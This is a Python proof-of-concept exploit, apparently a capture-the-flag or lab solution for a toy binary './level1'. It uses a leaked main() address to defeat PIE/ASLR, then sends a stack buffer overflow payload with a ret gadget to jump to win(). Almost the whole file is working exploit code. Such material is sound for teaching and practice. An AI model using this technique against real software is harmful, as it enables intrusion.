"""PIE/ASLR bypass proof-of-concept exploit for the ./level1 target binary.

Launches the vulnerable ./level1 binary, parses the runtime address of main()
printed to stdout, computes the PIE base address alongside the runtime addresses
of win() and a ret gadget using static binary offsets, and delivers a stack
buffer overflow payload to redirect execution to win().
"""

import subprocess

# Static offsets relative to the compiled ./level1 ELF PIE base address
OFFSET_MAIN = 0x121E      # Offset of main()
OFFSET_WIN = 0x11EE       # Offset of win()
OFFSET_VULN_RET = 0x11ed  # Offset of the ret instruction in vuln() (stack-alignment gadget)


def find_base_win_vuln(leaked_addr):
    """Compute runtime PIE base, win(), and ret-gadget addresses from a main() leak.

    Args:
        leaked_addr (str): Hexadecimal string of the leaked runtime address of main().

    Returns:
        tuple[str, str, str]: A 3-tuple of 0x-prefixed hex strings:
            - base: Calculated runtime PIE base address of the executable.
            - win: Calculated runtime address of win().
            - vuln_ret: Calculated runtime address of the ret gadget in vuln().
    """
    base = f"{int(leaked_addr,16)-OFFSET_MAIN:#x}"
    win = f"{int(leaked_addr,16)-OFFSET_MAIN+OFFSET_WIN:#x}"
    vuln_ret = f"{int(leaked_addr,16)-OFFSET_MAIN+OFFSET_VULN_RET:#x}"
    return base, win, vuln_ret 


def main():
    """Run the ./level1 target, resolve runtime addresses, and send the ret2win payload."""
    # Spawn the target binary with piped standard streams for interactive I/O
    proc = subprocess.Popen(["./level1"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

    # Read the initial line containing the leaked address of main()
    leaked_addr = proc.stdout.readline().decode()
    if "LEAK:" not in leaked_addr:
        print("failed")
        return

    # Extract the hex pointer token following "LEAK:" and resolve target runtime addresses
    leaked_addr = leaked_addr.split()[1]
    print(f"Leaked address: {leaked_addr}")
    base_addr, win_addr, vuln_ret = find_base_win_vuln(leaked_addr)
    print(f"Base address: {base_addr}\nWin address: {win_addr}\nVuln ret address: {vuln_ret}")

    # Pad 72 bytes to fill buf[64] plus the 8-byte saved frame pointer (RBP)
    for i in range(72):
        proc.stdin.write(b'\x00')

    # Overwrite the saved return address with a ret gadget to satisfy 16-byte x86-64 stack alignment
    proc.stdin.write(int(vuln_ret, 16).to_bytes(8, byteorder='little'))

    # Place the runtime address of win() next on the stack so the ret gadget jumps into it
    proc.stdin.write(int(win_addr, 16).to_bytes(8, byteorder='little')+b"\n")
    proc.stdin.flush()

    # Wait for process termination and display remaining output and exit status
    stdout_data, stderr_data = proc.communicate()
    print("STDOUT:", stdout_data.decode(errors="ignore"), end="")
    print("STDERR:", stderr_data.decode(errors="ignore"), end="")
    print("Return code:", proc.returncode)

    return


if __name__=="__main__":
    main()